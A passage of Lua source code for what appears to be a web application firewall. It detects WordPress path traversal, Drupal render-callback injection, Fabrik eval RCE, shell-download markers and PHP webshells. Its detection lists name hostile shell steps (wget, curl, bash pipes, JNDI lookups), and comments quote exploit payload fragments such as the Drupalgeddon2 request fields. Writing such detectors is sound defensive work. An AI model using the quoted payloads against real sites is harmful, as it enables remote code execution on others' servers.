    if k:find("[%z %.%[]") then k = php_var_name(k) end
    if k == name then dropped = dropped + 1 else kept[#kept + 1] = part end
  end
  return table.concat(kept, "&"), dropped
end

-- get_fields is cfm_waf.check's lazy php_request_fields getter, so the
-- field-keyed rules share one parse; a standalone caller passes nil.
local function request_fields(method, args, body, headers, get_fields)
  if get_fields then return get_fields() end
  return _M.php_request_fields(method, args, body, headers, _M.PHP_FIELDS_WANT)
end

-- The cheap pre-check for a rule keyed on a field: `word` must appear in the
-- memoized normalize(args & body) surface. It may only rule the field out when
-- that surface saw the request whole (both sides within body_budget) and when
-- the body is not multipart: a multipart field NAME can be split across
-- header lines (a continuation line, or rfc1867's 5120-byte line cut) and
-- need not appear whole anywhere. A value is never split, so a value-keyed
-- word may pass value_word = true to keep the gate on multipart too.
local function field_gate_open(method, args, body, headers, _nab, word, value_word)
  if not _nab then return true end
  local bn = body_budget(headers)
  if #(args or "") > bn or #(body or "") > bn then return true end
  if not value_word and method == "post" and body and body ~= ""
     and php_media_type(php_content_type(headers)) == "multipart/form-data" then
    return true
  end
  return has(_nab, word)
end

-- Rule 10017 — CVE-2026-87902 (GHSA-7hp8-65ch-5whp), WordPress core 4.7–7.1.1
-- unauth page-template path traversal → local .php include (→ RCE with
-- pearcmd.php and register_argc_argv=On). Source: the WordPress advisory and
-- the Wordfence entry supplied by the operator: get_page_template() builds
-- `page-{$pagename}.php` from the url-decoded `pagename` query var and did not
-- run it through the `..` check the neighbouring code used.
--
-- Keyed on the exact vector: a `pagename` value carrying a `..` segment. A real
-- pagename is a page slug path (`about`, `parent/child`) and never holds one.
-- WordPress reads query vars from $_POST before $_GET, so the query string and
-- a urlencoded or multipart POST body are checked, read as PHP reads them
-- (each_request_field). Every occurrence is examined, not just PHP's last
-- (PHP stops at max_input_vars, so the last one sent may not be the one used). The pretty-permalink route (the path itself becomes `pagename`)
-- is rule 103, which sees the raw request path.
--
-- `_nab` is the memoized normalize(args & body) surface from cfm_waf.check —
-- decoded and lowercased, so an encoded key still shows as `pagename`. When it
-- does not contain the word the request cannot carry the var and the rule
-- costs one find (field_gate_open says when that holds). The reader takes the
-- whole query string (nginx caps the request line at 64 KB) and the whole body
-- cfm.lua handed over (waf_body_max_len); the legacy multipart scan below it
-- keeps its body_budget(headers) cap (audits F09/F30).
-- Rule 10017's legacy scan reads a name's head only: "pagename" and the byte
-- after it (a NUL or `[`), each at most double %-encoded (`%25%37%30` for
-- `p`, 9 bytes), fit in 81.
local NAME_HEAD = 96
function _M.detect_cve_wp_pagename_traversal(uri, method, args, body, headers, _nab, get_fields)
  if not field_gate_open(method, args, body, headers, _nab, "pagename") then return nil end

  -- Every value PHP registers for `pagename` (php_request_fields: the query
  -- string, then for a POST the body as PHP parses it), key and value decoded
  -- separately, so a `%26` inside the value cannot split it.
  local f = request_fields(method, args, body, headers, get_fields)
  local t = f.pagename
  local found
  for i, v in ipairs(t or {}) do
    if has_dotdot_segment(normalize(v)) then
      if t.srcs[i] == "args" then return "ARG" end
      found = "BODY"
    end
  end
  if found then return found end

  -- And the pre-2026-10-08 multipart scan, kept beside the reader as an
  -- over-read: it reads every `name=` parameter (never `filename=`) without
  -- looking for a boundary, so it still catches a body the reader could not
  -- split. Since 2026-10-09 it reads each name's head only (below).
  if method ~= "post" or not body or body == "" then return nil end
  if not has(lower(php_content_type(headers)), "multipart/form-data") then return nil end
  -- Gated as on main: this scan only matches a name whose normalize() holds
  -- `pagename`, which _nab shows whenever it saw the request whole.
  local bn = body_budget(headers)
  if _nab and #(args or "") <= bn and #body <= bn and not has(_nab, "pagename") then return nil end
  local b  = cap(body, bn)
  local lb = lower(b)
  local pos = 1
  -- Linear. A run with no `;` or space (`-name=-name=…`) holds a `name=`
  -- every few bytes, and each name used to be read, and normalized, to the
  -- end of the run: quadratic, 0.5-1.3 s on a 32 KB body. Whether
  -- php_var_name(normalize(name)) is "pagename" depends only on the name's
  -- head: leading spaces, the word in at most double %-encoding, then the
  -- end, a NUL or `[...]`. Neither `;` nor a space is in the word, and a
  -- space after it becomes `_`. So a name is read from its first non-space
  -- byte up to its first `;` or whitespace, for at most NAME_HEAD bytes, and
  -- the scan resumes there: every byte is read about once, and a `;name=`
  -- that starts a real parameter is never inside the bytes skipped (even
  -- after a decoy `-name=` in another parameter's quoted value, read from
  -- its closing quote). A name that goes on past the bytes read matches only
  -- when its head settled it (a NUL or `[...]`), never on the bare word.
  -- What the bounds change: a `name=` inside another name, which PHP reads
  -- as part of that name (or after only whitespace or a line break, where
  -- PHP sees no new parameter); a name padded past NAME_HEAD with %-encoded
  -- spaces, which PHP (it does not decode a multipart name) never reads as
  -- `pagename`; and a `pagename[...]` array whose `]` lies past the head or
  -- after a `;`/space, which WordPress never reads as a page path. The value
  -- after the next blank line is found and checked once per blank line.
  local hs, he, checked_he
  while true do
    local _, e = lb:find("[^%w_]name%s*=%s*", pos)
    if not e then break end
    pos = e + 1
    local q = lb:sub(pos, pos)
    local name
    local ns = pos
    -- `cont`: the name goes on past the bytes read (cut at NAME_HEAD, or a
    -- quoted name stopped at a `;` or a space inside the quotes).
    local cont
    if q == '"' or q == "'" then
      ns = lb:find("[^ ]", pos + 1) or (#lb + 1)
      name = lb:sub(ns, ns + NAME_HEAD - 1):match(q == '"' and '^[^";%s]*' or "^[^';%s]*")
      local nb = lb:sub(ns + #name, ns + #name)
      cont = nb ~= "" and nb ~= q and nb ~= "\r" and nb ~= "\n"
    else
      name = lb:sub(pos, pos + NAME_HEAD - 1):match("^[^;%s]*")
      cont = #name == NAME_HEAD and lb:find("^[^;%s]", pos + #name) ~= nil
    end
    if ns + #name > pos then pos = ns + #name end
    -- The first byte decides most names: normalize() only decodes %XX and
    -- lowercases, so a name that does not start `%` or `p` stays unmatched,
    -- and one without a `%` is its own normalize().
    local c1 = name:sub(1, 1)
    local nn = (c1 == "%" or (c1 == "p" and (name:sub(1, 8) == "pagename" or name:find("%", 1, true))))
               and normalize(name)
    -- A name that goes on is `pagename` only if its head already settled
    -- it (a NUL, or `[...]`); a head that reads exactly the word does not.
    if nn and php_var_name(nn) == "pagename"
       and not (cont and nn:gsub("^ +", "") == "pagename") then
      if not hs or hs < pos then hs, he = b:find("\r?\n\r?\n", pos) end
      if not hs then break end
      if he ~= checked_he then
        checked_he = he
        local v = b:match("^[^\r\n]*", he + 1)
        if v and has_dotdot_segment(normalize(v)) then return "BODY" end
      end
    end
  end
  return nil
end

-- Rule 10030 — a Drupal render-array callback key sent as request data
-- (WAF_CVE:CVE_2026_108097:DRUPAL:REGION_CALLBACK,
--  WAF_CVE:CVE_2018_7600:DRUPAL:<KEY>)
-- A render array's `#`-keys name PHP callables Drupal calls while it renders.
-- Request data that lands in one is code execution: Drupalgeddon2
-- (CVE-2018-7600, Drupal 7/8: `name[#post_render][0]=array_map&name[#suffix]=
-- eval(...)`) and SA-CORE-2026-014 (CVE-2026-108097, Field UI, every Drupal
-- before 10.6.19 / 11.3.19 / 11.4.10: a row's `#region_callback` goes to
-- call_user_func_array). Drupal builds those keys server-side, so no form, API
-- or link sends one AS A KEY. Two places only, never the words in text (a
-- quoted search for "#pre_render", a code sample in a post, a Markdown link
-- `[#pre_render](...)` all carry them in a VALUE):
--   * a request-field NAME, as PHP splits the query and a urlencoded or
--     multipart body (each_request_field): `name[#post_render][0]`;
--   * a JSON object key, `"#key":`, read as json_decode reads it (`"\u0023key":`
--     and escaped letters too), in a JSON body (POST, PUT, PATCH: JSON:API and
--     REST updates), and `#region_callback` alone in a field value that is a
--     JSON document (`rows={"r1":{"#region_callback":...}}`, the lab-route
--     probe; a render array pasted whole into a field is not an attack);
--   * Drupal 7's `destination`, which it parses as a URL, so a key in its
--     query is a field name (`destination=node?q[%2523post_render][]=...`,
--     the node-delete Drupalgeddon2).
-- A 7-day read of all 8 edge nodes' access.log (2026-11-18) found these keys
-- only in attacks: the `#region_callback` probe and a Drupalgeddon2 payload
-- that reached a site with a 200.
-- region_callback first: a JSON field value is read for that one alone
_M._DRUPAL_RENDER_KEYS = { "region_callback", "post_render", "pre_render", "lazy_builder", "access_callback" }

do  -- own block: the module is at Lua's 200-locals limit
-- the key, when a field name holds `[#key]`
local function drupal_render_key_in_name(name)
  if not name:find("#", 1, true) then
    if not name:find("%", 1, true) then return nil end
    name = _form_unescape(name)                -- double-encoded `%2523`
    if not name:find("#", 1, true) then return nil end
  end
  name = lower(name)
  local keys = _M._DRUPAL_RENDER_KEYS
  for i = 1, #keys do
    if name:find("[#" .. keys[i] .. "]", 1, true) then return keys[i] end
  end
  return nil
end

-- JSON text as json_decode reads its strings: a `\uXXXX` below 0x80 becomes
-- its character (`"\u0023\u0072egion_callback"` is `#region_callback`), and
-- every other escape, a `\"` or a `\u0022` included, becomes \1, so no escaped
-- quote can open or close a key and no backslash is left.
local function json_unescape(j)
  if not j:find("\\", 1, true) then return j end
  return (j:gsub("\\(.)(%x?%x?%x?%x?)", function(c, hex)
    if c == "u" and #hex == 4 then
      local cp = tonumber(hex, 16)
      if cp < 0x80 and cp ~= 0x22 and cp ~= 0x5c then return string.char(cp) end
      return "\1"
    end
    return "\1" .. hex
  end))
end

-- the key, when JSON text `j` holds `"#key"` (the first `nkeys` keys, or
-- all) as an object key: the quoted
-- key, its opening quote not escaped, then `:`. Only text that writes a `#`,
-- a letter or `_` as `\u00XX` pays the unescape (WordPress and page builders
-- escape `<`, `>`, `&`, `'` and accents, never those).
local function drupal_render_key_in_json(j, nkeys)
  if not (j:find("#", 1, true) or j:find("\\u", 1, true)) then return nil end
  local raw = not (j:find("\\u0023") or j:find("\\u00[4-7]%x"))
  j = lower(raw and j or json_unescape(j))
  if not j:find("#", 1, true) then return nil end
  local keys = _M._DRUPAL_RENDER_KEYS
  for i = 1, nkeys or #keys do
    local lit = '"#' .. keys[i] .. '"'
    local init = 1
    while true do
      local a, e = j:find(lit, init, true)
      if not a then break end
      if (a == 1 or j:byte(a - 1) ~= 92) and j:find("^%s*:", e + 1) then return keys[i] end
      init = e + 1
    end
  end
  return nil
end

local function json_doc(v)
  return v:find("^%s*[{%[]") ~= nil
end

-- a large urlencoded source (query or body) is split only when its decoded
-- text holds the pieces of some key (`region` + `callback`, ...): the same
-- prefilter the other field-keyed rules use, except that a JSON escape that
-- can hide a key's `#`, letters or `_` (`\u0072egion`, also double-encoded)
-- always has it split
local drupal_render_skip
do
  local want = {}
  for _, k in ipairs(_M._DRUPAL_RENDER_KEYS) do want[k] = true end
  local hints = want_hints(want)
  drupal_render_skip = function(s)
    if #s < SOURCE_PREFILTER_MIN then return false end
    local d = lower(s:find("[%%+]") and _form_unescape(s) or s)
    if d:find("\\u0023") or d:find("\\u00[4-7]%x") or d:find("%%5cu00[2-7]%x") then return false end
    return not holds_hint(d, hints)
  end
end

-- a JSON body sent without a JSON Content-Type still gets the JSON budget
local JSON_CT = { ["Content-Type"] = "application/json" }

function _M.detect_cve_drupal_render_callback(method, args, body, headers)
  local hit
  each_request_field(method, args, body, headers, function(k, v, _, enc)
    if hit then return end
    hit = drupal_render_key_in_name(k)
    if hit or not v then return end
    if enc and v:find("[%%+]") then v = _form_unescape(v) end   -- as PHP: once
    if lower(k) == "destination" then
      -- Drupal 7 reads `destination` as a URL (drupal_parse_url), so its query
      -- registers fields: the node-delete Drupalgeddon2 sends
      -- `destination=node?q[%2523post_render][]=passthru`
      hit = drupal_render_key_in_name(v)
      return
    end
    -- a value that is a JSON document: only the Field UI row key, the one
    -- request data reaches as JSON (the lab-route probe); the others there are
    -- a pasted render array as often as an attack
    if not v:find("[#%%\\]") then return end
    -- a value double-encoded whole (no quote left after PHP's decode)
    if not v:find('"', 1, true) and v:find("%%22") then v = _form_unescape(v) end
    if json_doc(v) then hit = drupal_render_key_in_json(v, 1) end
  end, drupal_render_skip)
  if not hit and (method == "post" or method == "put" or method == "patch")
     and body and body ~= "" then
    local mt = php_media_type(php_content_type(headers)) or ""
    if mt:find("json", 1, true) then
      hit = drupal_render_key_in_json(cap(body, body_budget(headers)))
    elseif mt ~= "multipart/form-data" and mt ~= "application/x-www-form-urlencoded"
       and json_doc(body) then
      hit = drupal_render_key_in_json(cap(body, body_budget(JSON_CT)))
    end
  end
  return hit and hit:upper() or nil
end
end

-- Rule 10029 — CVE-2026-67282, Fabrik (Joomla) 1.0.0–4.6.7 unauth RCE. Source:
-- the operator's incident report for dmkomotinis.gr (earth, 2026-11-12) and
-- that site's edge log: the list filter takes `<table>___<element>[value]`
-- and, when the same element carries `[eval]` set, runs the value as PHP. The
-- attacker sent `…___aiton[value]=1;&…___aiton[eval]=1` probes, then the
-- file-writing payloads rule 332 reads. Fabrik's own list-filter form DOES
-- send `[eval]=0` in its POST body (cfm.waf.log, read 2026-11-19: Greek users
-- on iatreio.babourda.gr, isrodopis.gr; the access log carries no POST body,
-- so a first read of it saw only the attacker). A SET `[eval]` (not empty,
-- not "0") came only from the attacker, and only that is enforced.
--
-- Fires on a request field (query, urlencoded or multipart POST: Fabrik
-- reads $_REQUEST) whose key has an `[eval]` index, on a Fabrik request: an
-- `option` field `com_fabrik`, `fabrik` in the path (the SEF
-- /component/fabrik/ route) or the element name's `___` (a menu-alias route
-- carries neither of the others). Tags: EVAL_ARG / EVAL_BODY for a set value
-- (not empty, not "0"), EVAL_ZERO for `=0`: the form's own value, which runs
-- nothing, so the caller keeps it logonly whatever the rule's mode (it stays
-- recorded as evidence of a Fabrik list on the vhost).
--
-- It walks each_request_field (the reader under php_request_fields) itself,
-- not php_request_fields: that one registers `x[eval]` under `x`
-- (php_var_name), and the `[eval]` index is the whole signal here.
function _M.detect_cve_fabrik_listfilter_eval(uri, method, args, body, headers, _nab)
  -- value_word = true: a multipart field name is not url-encoded, so `eval`
  -- shows in _nab there too, and a multipart POST is not parsed blind.
  if not field_gate_open(method, args, body, headers, _nab, "eval", true) then return nil end
  local route = has(lower(uri or ""), "fabrik")
  -- Nothing names Fabrik in what the edge saw whole: no parse.
  if not route and _nab and not (has(_nab, "fabrik") or has(_nab, "___")) then
    local bn = body_budget(headers)
    if #(args or "") <= bn and #(body or "") <= bn then return nil end
  end
  local set_src, zero, seen_eval_key = nil, false, false
  each_request_field(method, args, body, headers, function(k, v, src, enc)
    local lk = lower(k)
    if enc and v:find("[%%+]") then v = _form_unescape(v) end
    if not route and lk:match("^%s*option$") and lower(v):match("^%s*com_fabrik") then route = true end
    if not lk:find("%[%s*eval%s*%]") then return end
    seen_eval_key = true
    if not route and lk:find("___", 1, true) then route = true end
    if v == "" then return end
    -- Only the exact string "0" is falsy in PHP (" 0", "0 " and "00" are not).
    if v == "0" then zero = true; return end
    if not set_src or src == "args" then set_src = src end
  end)
  if not seen_eval_key or not route then return nil end
  if set_src then return set_src == "args" and "EVAL_ARG" or "EVAL_BODY" end
  if zero then return "EVAL_ZERO" end
  return nil
end

-- A data: URI in the request PATH is a client-side artifact, not an attack: a
-- browser or link-preview crawler (e.g. facebookexternalhit) resolved an inline
-- `data:...` URI as a RELATIVE url, so the whole data: payload — a base64 image/
-- font, or inline JavaScript — arrives as the request path and 404s. Its content
-- is never reflected or executed by the origin, so the reflected-XSS / code-exec
-- URI heuristics must not scan it. Matches the `data:<type>/<subtype>` scheme
-- shape on the raw (still %-encoded) path; the mime prefix is literal there
-- (only the payload after the comma is %-encoded). Legit request paths do not
-- carry it. Scoped to the PATH only, so a real `?x=data:text/html,<script>`
-- attack in the QUERY STRING is unaffected.
local function uri_is_data_uri_path(uri)
  -- `%f[%a]` anchors `data:` at a scheme boundary (prev char not a letter), so a
  -- path segment like `/metadata:image/…` or `/userdata:foo` is NOT mistaken for
  -- a data: URI; `%a+/%a` requires the `<type>/<subtype>` mime shape.
  return lower(uri or ""):find("%f[%a]data:%a+/%a", 1, false) ~= nil
end
_M.uri_is_data_uri_path = uri_is_data_uri_path

function _M.detect_rce(uri, args, _s)
  local s = _s or scan_str(uri, args)

  if has(s, "${jndi:")   then return true end
  if has(s, "${j{n{d{i") then return true end
  if has(s, "$%7bjndi")  then return true end

  if has(s, ";wget ") then return true end
  if has(s, ";curl ") then return true end
  if has(s, "|bash")  then return true end
  if has(s, "|sh ")   then return true end
  if has(s, "`wget")  then return true end
  if has(s, "`curl")  then return true end

  -- Encoded-payload data URI paired with a code-exec CALL. Two FP guards, both
  -- targeting the same incident class (legit `data:*;base64,…` / inline-JS data
  -- URIs that a browser/crawler requested as a relative path — Facebook's
  -- link-preview crawler, a real Greek customer on epiplosou.gr — which
  -- false-positived this BLOCK-tier rule):
  --   1. The call markers are PAREN-ANCHORED (`eval(`/`exec(`/`system(`): `(` is
  --      not in the base64 alphabet, so it can never appear INSIDE a base64 blob,
  --      whereas the bare words "eval"/"exec"/"system" occur there by chance.
  --   2. Skipped entirely when the request PATH is a data: URI artifact — covers
  --      a legit inline script that both embeds a base64 asset AND calls `eval(`.
  -- The jndi/wget/curl/bash markers above stay FULL-surface (unguarded), so a
  -- real `/data:x,${jndi:…}` can't use the data: prefix to evade them.
  if not uri_is_data_uri_path(uri)
     and has(s, "base64,") and (has(s, "eval(") or has(s, "exec(") or has(s, "system(")) then
    return true
  end

  return false
end

-- Returns (action, tag) so the wire-up emits a sub-tag in the reason
-- string for log triage. Backwards-compatible at the rule-id level (607
-- is still the rule that fires) and at the family level (`WAF_EXPLOIT_METHOD`
-- is still the prefix); only the suffix is new (B2 extension).
function _M.detect_exploit_method(method)
  method = lower(method or "")

  if method == "trace"   then return "block",     "TRACE"   end
  if method == "track"   then return "block",     "TRACK"   end
  -- the CFM edge isn't a forward proxy, so any CONNECT we see is
  -- by definition out-of-place. Sub-tag captures that intent for log
  -- triage even though the action is unchanged.
  if method == "connect" then return "block",     "CONNECT_NOT_PROXY" end

  -- DAV methods (PROPFIND/SEARCH) are intentionally NOT flagged: ownCloud,
  -- Nextcloud, Outlook and other legit WebDAV clients depend on them and
  -- flagging them globally breaks login/sync for those vhosts.

  return nil, nil
end

-- ─────────────────────────────────────────────────────────────────────────────
-- LOGONLY-CLASS SAFER ROLLOUT DETECTORS (existing)
-- ─────────────────────────────────────────────────────────────────────────────

function _M.detect_php_wrappers(args, body, _ns)
  local s = _ns or normalize(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))
  if s == "" then return nil end

  if has(s, "php://")    then return "WRAP_PHP" end
  if has(s, "phar://")   then return "WRAP_PHAR" end
  if has(s, "data://")   then return "WRAP_DATA" end
  if has(s, "zip://")    then return "WRAP_ZIP" end
  if has(s, "expect://") then return "WRAP_EXPECT" end
  if has(s, "glob://")   then return "WRAP_GLOB" end

  return nil
end

function _M.detect_ip_host(host)
  local h = strip_host_port(host)
  if h == "" then return false end
  if is_ipv4_literal(h) then return true end
  if is_ipv6_literal(h) then return true end
  return false
end

-- Detect suspicious ASCII control characters.
-- Excludes TAB/LF/CR by only matching:
--   0x01-0x08, 0x0B, 0x0C, 0x0E-0x1F
--
-- Safer rollout:
--   * always inspect args
--   * inspect body only for textual payloads
--   * skip multipart/form-data bodies (binary uploads are noisy by design)
-- Known legitimate endpoints whose body/args routinely carry binary or packed
-- bytes that are not UTF-8 text and are not an encoding-bypass attempt. The
-- ctrl-chars (601) and bad-UTF8 (611) detectors skip these to avoid logonly FP
-- noise — observed heavily fleet-wide on Greek e-commerce admins + mobile
-- visitors (2026-06-25 five-server log review):
--   * WP Optimization Detective web-vitals store (packed metric payloads)
--   * WP media upload async-upload.php (raw image/file bytes)
local function is_known_binaryish_uri(uri)
  local u = lower(uri or "")
  if u == "" then return false end

  if u:match("^/wp%-json/optimization%-detective/")
     and has(u, "/url-metrics:store") then
    return true
  end

  local path = u:match("^[^?]*") or u
  if path:match("/wp%-admin/async%-upload%.php$") then
    return true
  end

  return false
end

-- The WordPress Optimization Detective beacon (the Performance Lab plugin's
-- url-metrics:store REST route): every visitor's browser posts it, and on
-- enateam.gr it carried control bytes for Greek visitors on every page
-- (2026-11-11..17). Exactly that route: the pretty permalink (with at most
-- one language segment in front, /en/wp-json/…), or ?rest_route= naming it on
-- the front controller. Anchored, or any request could skip 601 by carrying
-- the string (`/x.php/wp-json/…` reaches x.php as PATH_INFO, and a
-- rest_route= on /wp-login.php routes nothing).
local function is_od_url_metrics(uri, args)
  local OD_ROUTE = "/optimization-detective/v1/url-metrics:store"
  local u = lower(uri or "")
  local pre = u:match("^(.-)/wp%-json" .. OD_ROUTE:gsub("%-", "%%-") .. "/?$")
  if pre and (pre == "" or pre:match("^/[%w_%-]+$")) then return true end
  -- ?rest_route= only on the front controller (a WordPress language prefix
  -- such as /en/ or /pt-br/ allowed): on another app's /login it routes nothing.
  local lang = u:match("^/(%a%a)/") or u:match("^/(%a%a%-%a%a)/")
  local rest = lang and u:sub(#lang + 2) or u
  if not (rest == "/" or rest == "/index.php" or (lang and rest == "")) then
    return false
  end
  local rr = ("&" .. (args or "")):match("&rest_route=([^&]*)")
  if not rr then return false end
  rr = lower(_form_unescape(rr))
  return rr == OD_ROUTE or rr == OD_ROUTE:sub(2) or rr == OD_ROUTE .. "/"
end

-- Defined below detect_ctrl_chars (forward-declared: 601 calls it).
local is_textual_body_content_type

function _M.detect_ctrl_chars(args, body, headers, uri)
  if is_known_binaryish_uri(uri) then
    return false
  end
  if is_od_url_metrics(uri, args) then
    return false
  end

  -- The control bytes 601 flags: 0x01-0x1F except TAB, LF and CR (text).
  -- The query is searched as it arrives: a percent-encoded control byte
  -- (%01) is not decoded here.
  local a = args or ""
  if a ~= "" and a:find("[\x01-\x08\x0b\x0c\x0e-\x1f]") then
    return true
  end

  if not body or body == "" then
    return false
  end

  if not is_textual_body_content_type(php_content_type(headers)) then
    return false
  end

  -- In the body, 0x1E (the record separator) is not a hit: it is framing.
  -- Engine.IO v4 long-polling joins a POST's packets with it (Socket.IO,
  -- under any mount path), ASP.NET SignalR's JSON protocol ends every
  -- message with it, and RFC 7464 json-seq starts each record with it
  -- (2026-11-18, docs/waf.md FP case 13). None of them puts it in the query.
  if body:find("[\x01-\x08\x0b\x0c\x0e-\x1d\x1f]") then
    return true
  end

  return false
end

-- Whether a body is read as text by 601 / 611 / 404: decided by the MEDIA
-- TYPE, as PHP picks its POST reader (php_media_type), never by a substring
-- of the whole line. `application/x-www-form-urlencoded; x=multipart/form-data`
-- fills $_POST, and the substring test skipped it as multipart. Takes a raw
-- Content-Type or a media type (php_media_type is idempotent on one); 601
-- and 611 pass php_content_type(headers), every Content-Type line joined as
-- Apache hands them to PHP. (No wrapper local: the chunk is at Lua's
-- 200-local limit.)
-- The upload rules' `has(ct, "multipart/form-data")` gates stay substring
-- tests on purpose: they over-read (a body PHP reads as text is still
-- scanned), and every body PHP reads as multipart starts with that type.
function is_textual_body_content_type(content_type)
  local ct = php_media_type(content_type)
  if ct == "" then return true end

  if has(ct, "multipart/form-data")              then return false end
  if has(ct, "application/x-www-form-urlencoded") then return true end
  if has(ct, "application/json")                  then return true end
  if has(ct, "application/xml")                   then return true end
  if has(ct, "text/")                             then return true end

  return false
end

-- What a score can come from, as plain lowercase text: the PHP opener, a
-- superglobal, the global callables the scorer counts (`exec` also covers
-- shell_exec) and the webshell names (`wso` covers its version banners).
-- ONE list for 417's raw gate and the scorer's early-out below, so the two
-- cannot drift (the early-out once lacked assert / popen / proc_open, and a
-- body scoring 6 on two of them was dropped unscored).
_M.PHP_SCORE_MARKERS = { "<?", "$_", "eval", "assert", "system", "exec", "passthru",
  "popen", "proc_open", "b374k", "c99shell", "r57shell", "indoxploit", "0byt3m1n1",
  "weevelyshell", "wso" }
_M.php_score_marker_in = function(t)
  for _, m in ipairs(_M.PHP_SCORE_MARKERS) do
    if t:find(m, 1, true) then return true end
  end
  return false
end

-- The body 404's head pass cannot read as PHP gets it: a multipart body (by
-- its media type, as PHP chooses its reader), or a JSON one carrying a
-- \u00XX / \/ escape.
-- Rule 417 reads a short body only then (or when 404 did not run).
function _M.php_body_head_blind(body, headers)
  local mt = php_media_type(php_content_type(headers or {}))
  if mt == "multipart/form-data" then return true end
  -- Only the escapes json_unescape_ascii decodes change what 404 read
  -- (`\n`, `\"` are in nearly every JSON body and change nothing).
  body = body or ""
  return (body:find("\\u00", 1, true) or body:find("\\/", 1, true)) ~= nil
     and (has(mt, "json") or body:find("^%s*[%[{]") ~= nil)
end

-- cap_len: how much of the raw body to read; 404 reads its 2 KB head
-- (php_webshell_max_scan_len), rule 417 the whole body the edge read
-- (php_webshell_deep_scan_len). A deep read (417 only):
--   * first checks the raw body for a PHP_SCORE_MARKERS entry or an escape
--     that may decode to one (`%3C`, `%3F`, `%24`, `%5F`, `%25`, `\u00`), so a
--     form with none is never decoded. A score of 5 with no `<?` / `$_` needs
--     a callable or a webshell name; one spelled with %-encoded letters
--     passes the gate unread (residual). With min_score below 5 the gate is
--     off;
--   * reads a multipart body's plain text fields, each on its own and as PHP
--     hands them to the app, NOT percent-decoded (a webshell editor's or a
--     file manager's save form posted as multipart; file parts stay 402 /
--     415's), with the boundary read from every Content-Type line;
--   * reads a JSON body's \u00XX / \/ escapes as PHP's json_decode hands
--     them to the app (`<?php`, `$_POST`). 404's head pass does
--     not: it ships at challenge_v2, and that decoding is 417's burn-in.
-- Multipart is decided by the media type, as PHP does: `text/plain;
-- x=multipart/form-data` is a text body, and an urlencoded body with that
-- parameter is still read as urlencoded (it hid from 404 and 417 before).
-- as_field (internal): a multipart field value, read without decoding.
function _M.detect_php_webshell_body(body, headers, cap_len, as_field)
  if not body or body == "" then return nil end

  headers = headers or {}
  local mt = php_media_type(php_content_type(headers))
  local head_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  cap_len = tonumber(cap_len) or head_len
  local deep = cap_len > head_len
  local multipart = mt == "multipart/form-data"
  if multipart then
    if not deep then return nil end
  elseif not is_textual_body_content_type(mt) then
    return nil
  end

  local raw = cap(body, cap_len)
  -- Only escapes that can decode to `<`, `?`, `$`, `_` (or a double
  -- encoding, %25): `%20`, `%2F`, `%3D` are in nearly every form body and
  -- would open the gate for all of them.
  if deep and (tonumber(CFG.php_webshell_min_score) or 5) >= 5 then
    local lr = lower(raw)
    if not (_M.php_score_marker_in(lr)
            or (not as_field and (lr:find("%%3[cf]") or lr:find("%24", 1, true)
                                  or lr:find("%5f", 1, true) or lr:find("%25", 1, true)))
            or lr:find("\\u00", 1, true)) then
      return nil
    end
  end
  if multipart then
    -- Each text field on its own: a shell sits in one field, and markers
    -- spread over several ordinary fields must not add up to a score.
    local hit
    each_multipart_field(raw, php_content_type(headers), function(_, v)
      if not hit and v and #v > 0 then
        hit = _M.detect_php_webshell_body(v, { ["content-type"] = "text/plain" }, cap_len, true)
      end
    end)
    return hit
  elseif deep and (has(mt, "json") or raw:find("^%s*[%[{]")) then
    if raw:find("\\", 1, true) then raw = util.json_unescape_ascii(raw) end
  end

  local s = as_field and lower(raw) or normalize(raw)
  if s == "" then return nil end

  if mt == "application/x-www-form-urlencoded" then
    s = s:gsub("%+", " ")
  end

  -- Webshell self-identifying strings (W2 extension). These are constants
  -- and page-title markers found inside the source of well-known shells:
  -- they're specific enough that a bare prose mention almost never matches
  -- (no legitimate page contains "0byt3m1n1" or "indoxploit"), but the body
  -- is still gated by the early-out below so we don't pay scoring cost on
  -- requests that lack any PHP marker at all.
  local function ws_name_match()
    if has(s, "b374k")      then return "B374K"      end
    if has(s, "c99shell")   then return "C99SHELL"   end
    if has(s, "r57shell")   then return "R57SHELL"   end
    if has(s, "indoxploit") then return "INDOXPLOIT" end
    if has(s, "0byt3m1n1")  then return "0BYT3M1N1"  end
    if has(s, "weevelyshell") then return "WEEVELY"  end
    if has(s, "<title>c99")   then return "C99_TITLE"  end
    if has(s, "<title>r57")   then return "R57_TITLE"  end
    -- WSO ships under several version banners; the prefix is the stable bit.
    if has(s, "wso 2.") or has(s, "wso 4.") or has(s, "wso 5.") then return "WSO" end
    return nil
  end

  if not _M.php_score_marker_in(s) then
    return nil
  end

  local score = 0

  if has(s, "<?php") or has(s, "<?=") then
    score = score + 2
  end

  if has(s, "$_get") or has(s, "$_post") or has(s, "$_request")
     or has(s, "$_cookie") or has(s, "$_server") then
    score = score + 2
  end

  -- A call to the GLOBAL function `name(`. A method / static call
  -- (`$pdo->exec(`, `$x?->exec(`, `Foo::exec(`) or a declaration
  -- (`function exec(`) is not the shell builtin: PDO / SQLite3 ->exec() and
  -- PHPUnit ->assert() are everyday code, and before this check saving an
  -- ordinary PDO class through the cPanel File Manager editor scored
  -- <?php(+2) + exec(+3) = 5 and was blocked as RAW_EXEC (orion, 2026-09-28).
  --
  -- The exemption is ADJACENCY only:
  --   * `->` / `?->` immediately before the name, unless the `-` belongs to
  --     `--`: `$i-->system(` is PHP's `($i--) > system(...)`, a real call.
  --     Whitespace BEFORE the arrow is fine (the PSR-12 fluent chain
  --     `$this->db\n    ->exec(`): an arrow glued to the name is member access
  --     whatever precedes it;
  --   * `::` immediately before the name with an operand (identifier char,
  --     `)`, `]`, `}`) immediately before that;
  --   * `function` (optionally `&`) + spaces/tabs on the SAME line.
  -- Tolerating whitespace or a newline would let a comment steer it:
  -- `//->\nsystem(` or `//function\nsystem(` would skip a real call. So
  -- `$db -> exec(` and a declaration split across lines count as global calls
  -- (fail closed). `@exec(` / `\exec(` stay global calls.
  -- The look-behind is a bounded 24-byte window, the pattern is built once
  -- per name, and the answer is memoized for the tag phase below.
  local callable_memo = {}
  local function has_php_callable(name)
    local memo = callable_memo[name]
    if memo ~= nil then return memo end
    local pat = "%f[%a_]" .. name .. "%s*%("
    local found, init = false, 1
    while true do
      local i, j = s:find(pat, init)
      if not i then break end
      local pre = s:sub(i > 24 and i - 24 or 1, i - 1)
      local exempt = false
      local op = pre:sub(-2)
      if op == "->" then
        local k = #pre - 2
